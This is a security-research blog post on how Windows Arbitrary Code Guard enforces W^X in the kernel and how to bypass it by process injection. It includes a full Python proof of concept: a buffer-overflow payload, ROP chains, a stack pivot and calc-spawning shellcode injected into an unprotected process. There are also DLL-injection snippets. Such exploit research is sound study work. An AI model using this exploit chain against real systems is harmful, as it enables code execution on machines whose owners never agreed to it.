---
title: "ACG analysis & bypass"
description: "How Arbitrary Code Guard works inside the Windows kernel, why classic ROP fails against it, and how to get code execution anyway with ROP and process injection."
tags: [security-research, binary-exploitation, windows, pwn]
cover: /assets/img/acg/cover.jpg
medium: https://k45w4ra.medium.com/acg-analysis-bypass-58cff6097842
---
<details class="toc" markdown="1">
<summary>Contents</summary>

* toc
{:toc}

</details>

## Intro

This post is the result of my research into how ACG works internally and how to bypass it.

I was challenging myself with exploit development on Windows, so I built an app protected with DEP and ACG and tried to bypass the ACG part. I found good resources on the topic, but they all targeted browsers, and I'm not good enough with browsers to follow everything that was going on. So I decided to analyze ACG myself, learn how it works internally, and work out a bypass technique I could use.

> **Assumptions.** I assume we already know the PID of a process that isn't protected, instead of building a complicated ROP chain to enumerate processes. I also assume the app leaks its addresses, to keep the exploit simple.

## ACG analysis

### What Arbitrary Code Guard is

Arbitrary Code Guard (ACG) is a Windows process mitigation. Its purpose is to stop attacker-supplied bytes from ever running as native code inside a protected process. It does this by denying the process any way to create new executable code at runtime.

The memory manager enforces two rules for a process that has the policy enabled:

- **No new executable memory.** An allocation that asks for execute permission fails.
- **No turning data into code.** Changing the protection of existing memory so that it becomes executable also fails, if that memory did not come from an image file (a DLL or EXE on disk).

In both cases the operation fails with `STATUS_DYNAMIC_CODE_BLOCKED`. Everything the process did not load from an image stays non-executable, so ACG lets DEP do its job fully: even if an attacker redirects the instruction pointer into data pages, the processor refuses to execute them.

### Threat model and the W^X goal

The attack ACG addresses is a classic one. An exploit with a memory-safety bug writes shellcode into a writable buffer, and then needs that buffer to become executable. Historically there were two easy routes:

1. Allocate fresh memory that is both writable and executable (`VirtualAlloc` with an execute flag).
2. Take memory that is already writable and flip it to executable (`VirtualProtect`).

ACG removes both routes for private, non-image memory. The result is a strict **W^X** (write XOR execute) discipline: memory can be writable or executable, never both, and executable code can only come from images on disk. Data stays data.

This is why Microsoft pairs ACG with **Code Integrity Guard (CIG)**. ACG makes dynamic code impossible, and CIG makes sure only Microsoft-signed images can be loaded. Together they leave the attacker with no way to create new code in memory and no way to load their own unsigned code from disk.

### ACG among its sibling mitigations

ACG belongs to a family of mitigations that work at the memory-manager level. Knowing where each one's responsibility ends makes it clear what ACG does and does not block.

| Mitigation | What it controls | Relationship to ACG |
|---|---|---|
| DEP | Makes non-executable memory non-executable at the CPU level | Does nothing if the attacker can simply create executable memory; ACG closes exactly that gap |
| CIG | Which images may be mapped into the process (signed only) | Says nothing about code generated at runtime, which is ACG's domain |
| CFG | Which targets indirect calls may jump to | A different mechanism entirely (compiled into the binary and checked at runtime); complements ACG rather than overlapping with it |

### Configuring the policy

The policy can be turned on in several ways:

- At runtime, by the process itself, through `SetProcessMitigationPolicy` with the dynamic-code policy.
- Through the Exploit Protection settings in Windows Security.
- Through the Image File Execution Options registry settings for a specific executable.
- At process creation, through the attribute list passed to `CreateProcess`.

The policy has four options:

| Option | Meaning |
|---|---|
| `ProhibitDynamicCode` | Enforce the policy: the process may not generate dynamic code or modify existing executable code |
| `AllowThreadOptOut` | Allow individual threads to opt out of the policy via `SetThreadInformation` |
| `AllowRemoteDowngrade` | Allow a non-AppContainer process to relax the policy after it has been set |
| `AuditProhibitDynamicCode` | Audit mode: log violations without blocking them |

Only two of these, **enforce** and **audit**, feed directly into the per-operation decision. Thread opt-out works indirectly, by giving a thread a way to exempt itself. Remote downgrade only governs whether the policy can be changed later.

When a call is blocked, the user-mode application sees `ERROR_DYNAMIC_CODE_BLOCKED`.

### How the kernel makes the decision

At the heart of ACG is a single small check function in the memory manager, which I'll call the *gate*. Every memory operation that could produce executable non-image memory passes through it.

The gate is cheap by design. It looks at only three pieces of state that the kernel already keeps:

1. **The process's enforce flag:** is ACG turned on for this process?
2. **The process's audit flag:** should violations be logged?
3. **The current thread's opt-out flag:** has this particular thread exempted itself?

It combines these with the nature of the request itself: whether execute permission is being asked for, and whether the memory is backed by an image.

The process-level flags live in the same mitigation-flags field that the kernel uses for other process mitigations. The audit flags of the different policies form a family inside that field, so ACG's audit behaviour follows the same pattern as its siblings'.

The figure below shows the process's mitigation-flags field. The arrows mark the four ACG options: enforce, allow thread opt-out, allow remote downgrade, and audit. They sit right next to each other, and the audit flags of other policies appear in the same list.

![The MitigationFlags bit field at offset 0x750, with arrows on DisableDynamicCode, DisableDynamicCodeAllowOptOut, DisableDynamicCodeAllowRemoteDowngrade and AuditDisableDynamicCode](/assets/img/acg/eprocess-mitigation-flags.png){: width="1185" height="1053"}
*The `_EPROCESS` struct*

### The per-thread opt-out

When a thread opts out through `SetThreadInformation`, the kernel sets a flag on that thread's object. This flag is the kernel-side footprint of the opt-out. It is checked at every enforcement point, both in the gate and in the places where the check is copied inline. A thread that opted out is therefore exempt along every path, not just some of them.

The arrow marks that per-thread opt-out flag among the thread's other flags.

![The CrossThreadFlags bit field at offset 0x5a0, with an arrow on DisableDynamicCodeOptOut](/assets/img/acg/ethread-opt-out-flag.png){: width="1287" height="782"}
*The `_ETHREAD` struct*

### The three outcomes

Every pass through the gate ends in one of three outcomes.

#### 1. Allowed

This is the fast path, and it is taken in three situations:

- The process has no dynamic-code policy at all.
- The process is in audit-only mode.
- The process enforces the policy, but the calling thread has opted out.

The gate tells the caller the operation may proceed. Audit-only mode is not silent: if the audit flag is set, the gate logs an audit event first and only then allows the operation.

#### 2. Audit

The audit branch is reached either when the process is in audit-only mode, or when the process enforces the policy but the thread opted out. Before logging, the gate checks the opt-out state again. A thread that opted out never produces an audit event, so only the audit-only route actually logs.

The audit event goes to the Security-Mitigation event log. After writing it, the kernel clears the audit flag, so **audit events are one-shot**: you see the first violation, not every one.

#### 3. Blocked

The operation is blocked when all of these are true:

- The process enforces the policy.
- The calling thread has not opted out.
- The caller asked for executable access to memory that is not image-backed.

If the audit flag is also set, an enforcement event is written to the Security-Mitigation log. The audit flag is cleared afterwards, so this event is also one-shot. The gate then returns `STATUS_DYNAMIC_CODE_BLOCKED`, which travels back up to user mode as `ERROR_DYNAMIC_CODE_BLOCKED`.

### Decision summary

| Enforce | Audit | Thread opted out | Result |
|---|---|---|---|
| No | No | n/a | Allowed |
| No | Yes | n/a | Audit event logged (once), then allowed |
| Yes | any | Yes | Allowed, with no audit event |
| Yes | any | No | Blocked (enforce event logged once if audit is on) |

The flow chart shows the same decision as a picture. The arrows on the left follow the allowed and audit side; the arrows on the right follow the opt-out check and the blocked side.

![Flow chart of MiArbitraryCodeBlocked: enforce flag, thread opt-out and audit checks leading to either return 0 (allowed) or return 0xC0000604 (blocked)](/assets/img/acg/decision-flow.png){: width="2985" height="1555"}

The pseudocode of the check follows the same order. Each arrow names what that line does: the first test, the audit log, the allowed return, and then the blocked path with its one-shot enforce event.

![Decompiled MiArbitraryCodeBlocked with arrows naming each step of the check](/assets/img/acg/gate-pseudocode.png){: width="1627" height="677"}

### Telemetry

Beyond the Security-Mitigation events, the gate also emits a kernel memory trace event on every decision, marking whether the operation was allowed or blocked. This gives a detailed per-operation record, while the Security-Mitigation channel gives a single, high-level notice per policy.

### Where the kernel invokes the check

Microsoft documents two operations that ACG controls: executable allocations and executable protection changes. The places in the kernel that call the gate match that contract and fall into three groups:

- **Protection changes:** paths that compare old and new page protections and call the gate when execute permission is being added.
- **Allocation and commit:** paths that create or commit virtual memory with execute permission.
- **Mapping:** paths that set up memory mappings, where executable non-image views are created.

Two points stand out:

- **Inline copies of the check.** Some memory-management functions do not call the gate; they repeat the check themselves (process enforce flag, then thread opt-out, then fail). These copies block the operation the same way but do **not** emit any telemetry, so a block on these paths leaves no trace event.
- **Reachable from non-paged contexts.** At least one caller runs in non-paged memory-management code, which means the check is part of low-level memory-management paths and not only the ordinary system-call path.

### Key takeaways

- ACG enforces W^X on a process: executable code can only come from images on disk.
- It closes the gap DEP leaves open, and together with CIG it cuts off both new code in memory and unsigned code from disk.
- The kernel decision rests on three flags: process enforce, process audit, and thread opt-out.
- Every check ends as allowed, audited, or blocked. Audit and enforce log events fire only once per arming.
- The check is applied consistently across allocation, protection-change and mapping paths, including inline copies that block without logging.

## Why classic ROP won't work

First, let's reverse some functions in `KernelBase.dll` to understand why a classic ROP chain fails against an ACG-protected process.

### VirtualProtect and VirtualProtectEx

```c
BOOL VirtualProtect(
  LPVOID lpAddress,
  SIZE_T dwSize,
  DWORD  flNewProtect,
  PDWORD lpflOldProtect
);
```

The function takes four parameters: the address and size of the region, the new protection, and a pointer that receives the old protection. As the decompiled code below shows, both functions internally call `NtProtectVirtualMemory` to change the memory protection.

![Decompiled VirtualProtect with arrows on its two calls to NtProtectVirtualMemory](/assets/img/acg/virtualprotect.png){: width="2103" height="1248"}
*`VirtualProtect`*

![Decompiled VirtualProtectEx with arrows on its two calls to NtProtectVirtualMemory](/assets/img/acg/virtualprotectex.png){: width="1607" height="1247"}
*`VirtualProtectEx`*

### VirtualAlloc and VirtualAllocEx

The same pattern applies here: both functions internally call `NtAllocateVirtualMemory` to reserve or commit memory with the requested protection.

![Decompiled VirtualAlloc with an arrow on its call to NtAllocateVirtualMemory](/assets/img/acg/virtualalloc.png){: width="1929" height="1115"}
*`VirtualAlloc`*

![Decompiled VirtualAllocEx with an arrow on its call to NtAllocateVirtualMemory](/assets/img/acg/virtualallocex.png){: width="1616" height="1230"}
*`VirtualAllocEx`*

### WriteProcessMemory

```c
BOOL WriteProcessMemory(
  HANDLE  hProcess,
  LPVOID  lpBaseAddress,
  LPCVOID lpBuffer,
  SIZE_T  nSize,
  SIZE_T  *lpNumberOfBytesWritten
);
```

According to the decompiled code from `KernelBase.dll`, the first thing `WriteProcessMemory` does before calling `NtWriteVirtualMemory` is call `NtProtectVirtualMemory`. Why? Because writing to a region without write permission triggers an access violation. So it temporarily grants the right permission, writes the bytes, then restores the original protection.

![Decompiled call to NtProtectVirtualMemory that sets a writable protection](/assets/img/acg/wpm-protect.png){: width="427" height="140"}
*First, make the region writable*

![Decompiled call to NtWriteVirtualMemory that copies the buffer](/assets/img/acg/wpm-write.png){: width="607" height="180"}
*Then write the bytes*

![Decompiled second call to NtProtectVirtualMemory that restores the old protection](/assets/img/acg/wpm-restore.png){: width="460" height="137"}
*Then restore the old protection*

### The key takeaway

Every path that could make a memory region executable (`VirtualProtect`, `VirtualAlloc`, or the protect-before-write step inside `WriteProcessMemory`) funnels through the same two syscalls: `NtProtectVirtualMemory` and `NtAllocateVirtualMemory`. These two are the choke point where the kernel enforces memory-permission policy on a process.

A classic ROP chain bypasses DEP by returning into `VirtualProtect()` (or directly into `NtProtectVirtualMemory`) to flip a data page to `PAGE_EXECUTE_READWRITE`, then redirecting execution into it. This works fine against DEP alone, but it assumes the kernel will honor the protection change unconditionally. With ACG on, it won't.

## The bypass technique

We now understand how ACG works internally and why classic ROP fails against it. So how can we get what we want (a reverse shell) without interacting with ACG at all?

After thinking about it for a moment, I realized there are two techniques I could use:

1. Pure ROP
2. Process injection

This post focuses on process injection. Here is some pseudo-C that shows what we need to do:

```cpp
#include <Windows.h>
#include <stdio.h>

int main(int argc, const char* argv[]) {
 unsigned char shellcode[] = "ropchain"
  "shellcode";

 PVOID pivot = (PVOID)0x123; //Pivot Gadget

 DWORD PID = atoi(argv[1]);
 HANDLE hProc = ::OpenProcess(PROCESS_ALL_ACCESS, FALSE, PID);

 HMODULE KernelBaseAddress = ::LoadLibraryW(L"KernelBase.dll");
 PVOID KERNELBASE_READ_WRITE_SECTION = KernelBaseAddress + 0x3B6EB8;
 printf("KernelBase Address: %p\n", KernelBaseAddress);
 printf("KernelBase Read & Write Section: %p\n", KERNELBASE_READ_WRITE_SECTION);

 ::WriteProcessMemory(hProc, KERNELBASE_READ_WRITE_SECTION, shellcode, sizeof(shellcode), NULL);
 HANDLE hThread = ::CreateRemoteThread(hProc, NULL, 0, (LPTHREAD_START_ROUTINE)pivot, KERNELBASE_READ_WRITE_SECTION, 0, NULL);

 ::CloseHandle(hThread);
 ::CloseHandle(hProc);
 return 0;
}
```

The buffer holds a ROP chain followed by the shellcode. The steps are:

1. Open a handle to the target process.
2. Calculate the address of a read-write section in `KernelBase.dll`.
3. Write our buffer there with `WriteProcessMemory`.
4. Create a remote thread whose start routine is a pivot gadget and whose parameter is our ROP chain.

### The pivot gadget

```nasm
mov rdx,[rcx+0x50] ; mov rbp,[rcx+0x18] ; mov rsp,[rcx+0x10] ; jmp rdx
```

You may be asking how this makes `rsp` point to our buffer. `rsp` gets the value at `[rcx+0x10]`, and the gadget ends with `jmp rdx`, which takes the value at `[rcx+0x50]`. This drawing makes it easier to understand:

![Hand drawing: rcx points to the parameter, [rcx+0x10] holds the address of the first ROP gadget at rcx+0x50, and jmp rdx starts the chain that sits before the shellcode](/assets/img/acg/pivot-drawing.png){: width="2070" height="1245"}

We put the address of `[rcx+0x50]` in `[rcx+0x10]`, and `[rcx+0x50]` is where our chain starts. When `jmp rdx` executes, the stack pointer already points to the start of our ROP chain, so the chain runs without errors.

But why this gadget? You could normally use any gadget that pivots the stack, but not in this scenario, because our ROP chain and shellcode are passed through the `lpParameter` argument of `CreateRemoteThread`.

![CreateRemoteThread prototype with arrows: lpStartAddress is the pivot gadget, lpParameter is the ROP chain plus shellcode](/assets/img/acg/createremotethread.png){: width="899" height="298"}

When the thread starts, `lpParameter` is in `rcx`, because it is the first argument of the start routine. If you have done DLL injection before, you will recognize this. So we need a gadget that loads `rsp` from memory pointed to by `rcx`.

### What about ASLR?

Some of you will ask how we deal with ASLR.

System DLLs such as `ntdll.dll` and `KernelBase.dll` are known DLLs (you can see them with WinObj). The memory manager loads each one into physical memory once, and every process that needs the DLL maps that same section.

![Diagram of two processes whose virtual pages map to the same physical memory](/assets/img/acg/shared-physical-memory.png){: width="592" height="363"}

Windows picks the base address of these DLLs once per boot, so every process sees them at the same virtual address. An address leaked from the protected process is also valid in the target process, and that is why ASLR isn't a problem here.

This is how a virtual address is translated to a physical one. Each process has its own page tables, so several processes can map the same physical page at the same virtual address:

![x64 address translation through the page map level 4, page directory pointer, page directory and page table](/assets/img/acg/address-translation.png){: width="1296" height="721"}

If you want to know more about address translation, try these:

- [Getting Physical: Extreme abuse of Intel based Paging Systems, part 1](https://www.coresecurity.com/core-labs/articles/getting-physical-extreme-abuse-of-intel-based-paging-systems-part-1)
- [Getting Physical: Extreme abuse of Intel based Paging Systems, part 2 (Windows)](https://www.coresecurity.com/core-labs/articles/getting-physical-extreme-abuse-of-intel-based-paging-systems-part-2-windows)
- [Getting Physical: Extreme abuse of Intel based Paging Systems](https://www.coresecurity.com/core-labs/articles/getting-physical-extreme-abuse-of-intel-based-paging-systems)

Classic DLL injection relies on the same fact. It passes the address of `LoadLibraryW` from its own process as the start routine in another one:

```cpp
int main(int argc, char *argv[]) {
 HANDLE processHandle;
 PVOID remoteBuffer;
 wchar_t dllPath[] = TEXT("C:\\experiments\\evilm64.dll");

 printf("Injecting DLL to PID: %i\n", atoi(argv[1]));
 processHandle = OpenProcess(PROCESS_ALL_ACCESS, FALSE, DWORD(atoi(argv[1])));
 remoteBuffer = VirtualAllocEx(processHandle, NULL, sizeof dllPath, MEM_COMMIT, PAGE_READWRITE);
 WriteProcessMemory(processHandle, remoteBuffer, (LPVOID)dllPath, sizeof dllPath, NULL);
 PTHREAD_START_ROUTINE threatStartRoutineAddress = (PTHREAD_START_ROUTINE)GetProcAddress(GetModuleHandle(TEXT("Kernel32")), "LoadLibraryW");
 CreateRemoteThread(processHandle, NULL, 0, threatStartRoutineAddress, remoteBuffer, 0, NULL);
 CloseHandle(processHandle);

 return 0;
}
```

Credit for this code: [ired.team, DLL injection](https://www.ired.team/offensive-security/code-injection-process-injection/dll-injection).

### Fixing the stack

There was also an issue when executing the shellcode. It calls `WinExec`, which internally calls `CreateProcessInternalW`, which uses about 0x2700 bytes of stack. Running that on the `.data` pivot smashes KernelBase globals (for example the one at `KERNELBASE+0x3B4170`, which `CreateProcessInternalW` loads and dereferences).

So I added a small stub before the shellcode. It switches to the thread's real stack (`TEB.StackBase`) first:

```nasm
mov  rsp, qword ptr gs:[8]
sub  rsp, 0x800
jmp  short shellcode
```

### The full chain

In the first, ACG-protected process:

1. Open a handle to the target process, using the PID we already know.
2. Write our ROP chain, stub and shellcode into the `KernelBase.dll` data section.
3. Create a thread that runs the pivot gadget and starts the ROP chain.

In the second process:

1. The pivot gadget executes.
2. The ROP chain makes the shellcode region execute-read.
3. The stub sets up the stack.
4. The shellcode runs.

And the calculator spawns on your system:

![Windows desktop with the exploit's terminal output, a server window that says ACG is active, and the calculator open](/assets/img/acg/calc.jpg){: width="2552" height="1372"}

## Full PoC

I asked an AI to regenerate the script with comments, to make it easier for you to read. The module bases at the top are left empty: fill in the addresses your target leaks.

```python
import socket
import struct
import sys
from pwn import *

NTDLLBASE  =
KERNELBASE =
UCRT       =
KERNEL32   =
# SEC is placed at the end of the page *before* the shellcode page.
# Stub + shellcode land on KERNELBASE+0x3B7000.  That page's only
# RIP-relative references are reads at 0x3B7B90/0x3B7FD8, above the blob.
# SystemRangeStart (KERNELBASE+0x3B5570), which KernelBaseDllInitialize
# rewrites on every new thread, stays in the RW page at 0x3B5000.
# The pivot stack also gets ~0xC00 bytes of clearance before the nearest
# referenced global below it (0x3B62A0).
KERNELBASE_READ_WRITE_SECTION = KERNELBASE + 0x3B6EB8

# pivot: mov rdx,[rcx+0x50] ; mov rbp,[rcx+0x18] ; mov rsp,[rcx+0x10] ; jmp rdx
PIVOT_ADDR = NTDLLBASE + 0x16BA55

# PID used by the stage-1 OpenProcess call.  The local test scripts import
# this module without arguments, so keep a default; when run directly,
# argv[3] overrides it (decimal or 0x-prefixed hex).

HOST = sys.argv[1]
PORT = int(sys.argv[2])
PID = int(sys.argv[3], 0)

shellcode =  b""
shellcode += b"\xfc\x48\x83\xe4\xf0\xe8\xc0\x00\x00\x00\x41"
shellcode += b"\x51\x41\x50\x52\x51\x56\x48\x31\xd2\x65\x48"
shellcode += b"\x8b\x52\x60\x48\x8b\x52\x18\x48\x8b\x52\x20"
shellcode += b"\x48\x8b\x72\x50\x48\x0f\xb7\x4a\x4a\x4d\x31"
shellcode += b"\xc9\x48\x31\xc0\xac\x3c\x61\x7c\x02\x2c\x20"
shellcode += b"\x41\xc1\xc9\x0d\x41\x01\xc1\xe2\xed\x52\x41"
shellcode += b"\x51\x48\x8b\x52\x20\x8b\x42\x3c\x48\x01\xd0"
shellcode += b"\x8b\x80\x88\x00\x00\x00\x48\x85\xc0\x74\x67"
shellcode += b"\x48\x01\xd0\x50\x8b\x48\x18\x44\x8b\x40\x20"
shellcode += b"\x49\x01\xd0\xe3\x56\x48\xff\xc9\x41\x8b\x34"
shellcode += b"\x88\x48\x01\xd6\x4d\x31\xc9\x48\x31\xc0\xac"
shellcode += b"\x41\xc1\xc9\x0d\x41\x01\xc1\x38\xe0\x75\xf1"
shellcode += b"\x4c\x03\x4c\x24\x08\x45\x39\xd1\x75\xd8\x58"
shellcode += b"\x44\x8b\x40\x24\x49\x01\xd0\x66\x41\x8b\x0c"
shellcode += b"\x48\x44\x8b\x40\x1c\x49\x01\xd0\x41\x8b\x04"
shellcode += b"\x88\x48\x01\xd0\x41\x58\x41\x58\x5e\x59\x5a"
shellcode += b"\x41\x58\x41\x59\x41\x5a\x48\x83\xec\x20\x41"
shellcode += b"\x52\xff\xe0\x58\x41\x59\x5a\x48\x8b\x12\xe9"
shellcode += b"\x57\xff\xff\xff\x5d\x48\xba\x01\x00\x00\x00"
shellcode += b"\x00\x00\x00\x00\x48\x8d\x8d\x01\x01\x00\x00"
shellcode += b"\x41\xba\x31\x8b\x6f\x87\xff\xd5\xbb\x9b\xdb"
shellcode += b"\x31\xf0\x41\xba\xa6\x95\xbd\x9d\xff\xd5\x48"
shellcode += b"\x83\xc4\x28\x3c\x06\x7c\x0a\x80\xfb\xe0\x75"
shellcode += b"\x05\xbb\x47\x13\x72\x6f\x6a\x00\x59\x41\x89"
shellcode += b"\xda\xff\xd5\x63\x61\x6c\x63\x2e\x65\x78\x65"
shellcode += b"\x00"

# ============================================================================
# Blob that gets written into KernelBase .data (RW):
#
#   SEC + 0x000  param struct for the pivot gadget
#                  +0x10 -> SEC+0x60   (new RSP)
#                  +0x18 -> 0          (new RBP)
#                  +0x50 -> ntdll ret  (pivot jmp target)
#                  +0x58 -> oldprot scratch for VirtualProtect
#   SEC + 0x060  remote ROP: VirtualProtect(stub, len, RX, &old) -> stub
#   SEC + 0x148  stack-switch stub (page-aligned: SEC page offset is 0xEB8)
#   SEC + 0x168  shellcode
#
# Pivot sets RSP = SEC+0x60 and jumps to the ntdll ret -> chain runs on
# the copied ROP.  VirtualProtect makes the stub/shellcode page RX, then
# the stub loads the real thread stack from TEB.StackBase and jumps into
# the shellcode, so WinExec/CreateProcessInternalW cannot overwrite
# KernelBase .data globals.
# ============================================================================
SEC        = KERNELBASE_READ_WRITE_SECTION
PARAM_OFF  = 0x000
CHAIN_OFF  = 0x060
SC_OFF     = 0x148          # SEC+0x148 == KERNELBASE+0x3B7000 (page aligned)
SCRATCH    = SEC + 0x58     # stays in the RW page (SC page is the RX one)

# The stock payload calls WinExec -> CreateProcessInternalW, which uses
# ~0x2700 bytes of stack.  Running that on the .data pivot smashes
# KernelBase globals (e.g. the qword at KERNELBASE+0x3B4170 that
# CreateProcessInternalW loads and dereferences), so the stub
# switches to the thread's real stack (TEB.StackBase) before the payload.
STUB_LEN   = 0x20
stub  = b"\x65\x48\x8b\x24\x25\x08\x00\x00\x00"      # mov rsp, qword ptr gs:[8]
stub += b"\x48\x81\xec\x00\x08\x00\x00"               # sub rsp, 0x800
stub += b"\xe9" + struct.pack("<i", STUB_LEN - 0x15)  # jmp shellcode at +0x20
stub += b"\x90" * (STUB_LEN - len(stub))
assert len(stub) == STUB_LEN

param = bytearray(CHAIN_OFF)
param[0x10:0x18] = p64(SEC + CHAIN_OFF)      # new RSP
param[0x18:0x20] = p64(0)                    # new RBP
param[0x50:0x58] = p64(NTDLLBASE + 0x1159)   # ret -> start popping ROP

remote  = b""
remote += p64(NTDLLBASE + 0x126E3E) + p64(SEC + SC_OFF)   # pop rcx ; stub
remote += p64(NTDLLBASE + 0x2FFD2)  + p64(len(stub) + len(shellcode)) # size
remote += p64(NTDLLBASE + 0x6AB35)  + p64(0x20)           # pop r8  ; PAGE_EXECUTE_READ
remote += p64(NTDLLBASE + 0x1274D6) + p64(SCRATCH) + p64(0) + p64(0)  # pop r9/r10/r11
remote += p64(NTDLLBASE + 0x1159)                          # ret (align pad)
remote += p64(KERNELBASE + 0xC2260)                        # VirtualProtect
remote += p64(NTDLLBASE + 0x18C6D) + p64(0) * 7            # add rsp,0x38 ; ret
remote += p64(SEC + SC_OFF)                                # ret into stub

target_blob = bytes(param) + remote
target_blob += b"\x00" * (SC_OFF - len(target_blob))
target_blob += stub
target_blob += shellcode

assert len(shellcode) == 0x114, hex(len(shellcode))
assert len(target_blob) == SC_OFF + STUB_LEN + len(shellcode) == 0x27C, hex(len(target_blob))

# ============================================================================
# Stage-1 ROP (runs in the socket server process)
# ============================================================================
N_SLED = 21        # RDX = &delta0 + 0x20*N_SLED = blob address on the stack

rop  = p64(NTDLLBASE + 0x6BFC)             # pop r13 ; ret
rop += p64(NTDLLBASE + 0x13D49)            # add rsp,8 ; ret   (r13 trampoline)

# ---- hProc = OpenProcess(PROCESS_ALL_ACCESS, FALSE, PID)
rop += p64(NTDLLBASE + 0x126E3E)           # pop rcx ; ret
rop += p64(0x1FFFFF)                       # PROCESS_ALL_ACCESS
rop += p64(NTDLLBASE + 0x2FFD2)            # pop rdx ; ret
rop += p64(0)
rop += p64(NTDLLBASE + 0x6AB35)            # pop r8 ; ret
rop += p64(PID)                            # PID
rop += p64(KERNELBASE + 0x1BEE0)           # OpenProcess
rop += p64(NTDLLBASE + 0x18C6D)            # add rsp,0x38 ; ret
rop += p64(0) * 7

# ---- R14 = hProc
rop += p64(NTDLLBASE + 0xCEAE5)            # push rax ; pop r14 ; ret

# ---- RDX = address of the blob on the victim stack (delta sled)
rop += p64(NTDLLBASE + 0x6AB36)            # pop rax ; ret
rop += p64(NTDLLBASE + 0x13D49)            # add rsp,8 ; ret
rop += p64(NTDLLBASE + 0x16A467)           # mov rdx,rsp ; call rax
rop += p64(KERNELBASE + 0x73EA1) * N_SLED  # add rdx,0x20 ; add rax,rdx ; ret

# ---- RDX -> R8  (R8 = blob source for WriteProcessMemory)
rop += p64(NTDLLBASE + 0x6AB35)            # pop r8 ; ret
rop += p64(NTDLLBASE + 0x165CE1)           # add rsp,0x20 ; pop rdi ; ret
rop += p64(KERNELBASE + 0x195F00)          # mov [rsp+0x10],rdx ; ... ; ret
rop += p64(NTDLLBASE + 0x1159)             # ret
rop += p64(NTDLLBASE + 0x6AB35)            # pop r8 ; ret  -> R8 = RDX
rop += p64(0) * 7

# ---- WriteProcessMemory(hProc, SEC, blob, len(blob), NULL)
rop += p64(NTDLLBASE + 0x1274D6)           # pop r9 ; pop r10 ; pop r11 ; ret
rop += p64(len(target_blob))               # nSize
rop += p64(0) * 2
rop += p64(UCRT + 0x4A4A1)                 # mov rcx,r14 ; call r13  -> RCX = hProc
rop += p64(NTDLLBASE + 0x2FFD2)            # pop rdx ; ret
rop += p64(SEC)                            # lpBaseAddress
rop += p64(NTDLLBASE + 0x1159)             # ret (alignment pad)
rop += p64(KERNELBASE + 0x8E1B0)           # WriteProcessMemory
rop += p64(NTDLLBASE + 0x18C6D)            # add rsp,0x38 ; ret
rop += p64(0) * 7

# ---- CreateRemoteThread(hProc, NULL, 0, PIVOT, SEC, 0, NULL)
rop += p64(UCRT + 0x4A4A1)                 # mov rcx,r14 ; call r13  -> RCX = hProc
rop += p64(NTDLLBASE + 0x2FFD2) + p64(0)   # RDX = lpThreadAttributes = NULL
rop += p64(NTDLLBASE + 0x6AB35) + p64(0)   # R8  = dwStackSize = 0
rop += p64(NTDLLBASE + 0x1274D6) + p64(PIVOT_ADDR) + p64(0) + p64(0)  # R9 = start
rop += p64(NTDLLBASE + 0x1159)             # ret pad
rop += p64(NTDLLBASE + 0x1159)             # extra pad (stack alignment, see notes)
rop += p64(KERNELBASE + 0x18E240)          # CreateRemoteThread
rop += p64(NTDLLBASE + 0x18C6D)            # add rsp,0x38 ; ret
# [rsp+0x28] = lpParameter = SEC (5th slot), flags and thread id = 0
rop += p64(0) * 4 + p64(SEC) + p64(0) * 2

# ---- CloseHandle(hThread)
rop += p64(UCRT + 0x49B32)                 # mov rcx,rax ; call r13
rop += p64(NTDLLBASE + 0x1159) * 2         # alignment pads
rop += p64(KERNELBASE + 0x1EA80)           # CloseHandle
rop += p64(NTDLLBASE + 0x18C6D)            # add rsp,0x38 ; ret
rop += p64(0) * 7

# ---- park (ntdll+0x12D6A is literally EB FE = jmp $)
rop += p64(NTDLLBASE + 0x12D6A)
rop += p64(0)

BLOB_OFF_FROM_DELTA = len(rop) // 8 - (21)
assert len(rop) == 105 * 8, len(rop)
assert BLOB_OFF_FROM_DELTA * 8 == 0x20 * N_SLED

payload = b"A" * 504 + rop + target_blob

s = socket.create_connection((HOST, PORT))
s.sendall(payload)
print("sent:", len(payload))
s.close()
```

## References

1. Microsoft Learn. [PROCESS_MITIGATION_DYNAMIC_CODE_POLICY (winnt.h)](https://learn.microsoft.com/en-us/windows/win32/api/winnt/ns-winnt-process_mitigation_dynamic_code_policy): policy structure, audit and enforce flags, thread opt-out bits.
2. Microsoft Learn. [SetProcessMitigationPolicy function (processthreadsapi.h)](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-setprocessmitigationpolicy): how the policy is applied; it can only be strengthened.
3. Microsoft Learn. [Exploit protection reference, Microsoft Defender for Endpoint](https://learn.microsoft.com/en-us/defender-endpoint/exploit-protection-reference): the Arbitrary code guard, Code integrity guard and CFG sections.
4. Microsoft Learn. [SetThreadInformation function (processthreadsapi.h)](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-setthreadinformation).
5. OSR Community. [ZwAllocateVirtualMemory() and STATUS_DYNAMIC_CODE_BLOCKED (0xC0000604)](https://community.osr.com/t/zwallocatevirtualmemory-problem-on-8-1-kernel-is-it-new-windows-protection/52055).
6. Stack Overflow. [Error 0xc0000017 (to ntoskrnl.exe) and 0xc0000604 (to win32k.sys)](https://stackoverflow.com/questions/46992410/zwmapviewofsection-error-0xc0000017-to-ntoskrnl-exe-and-0xc0000604-to-win32k): description of NTSTATUS 0xc0000604.
7. repnz/etw-providers-docs. [Microsoft-Windows-Threat-Intelligence manifest](https://github.com/repnz/etw-providers-docs/blob/master/Manifests-Win10-17134/Microsoft-Windows-Threat-Intelligence.xml): GUID f4e1897c-bb5d-5668-f1d8-040f4d8dd344; events 1 to 14 are VM-operation telemetry (AllocVm, ProtectVm, MapView, QueueUserApc, SetThreadContext, ReadVm, WriteVm; remote and local).
8. winevt-kb. [Provider Microsoft-Windows-Threat-Intelligence](https://winevt-kb.readthedocs.io/en/latest/sources/eventlog-providers/Provider-Microsoft-Windows-Threat-Intelligence.html).
9. bordergate. [ETW Threat Intelligence](https://www.bordergate.co.uk/etw-threat-intelligence): provider GUID and `_ETW_GUID_ENTRY` internals.
10. maisie.ng. [Introduction into Microsoft Threat Intelligence Drivers (ETW-TI)](https://maisie.ng/blog/introduction-into-microsoft-threat-intelligence-drivers-etw-ti).
11. jonny-jhnson.dev. [Peeling Back the Mask: How the Threat Intelligence Provider is Protected](https://jonny-jhnson.dev/blog/peeling-back-the-mask-how-the-threat-intelligence-provider-is-protected).
12. microsoft/win32metadata. [Recompiled winerror.h](https://raw.githubusercontent.com/microsoft/win32metadata/main/generation/WinSDK/RecompiledIdlHeaders/shared/winerror.h): ERROR_DYNAMIC_CODE_BLOCKED = 1655.
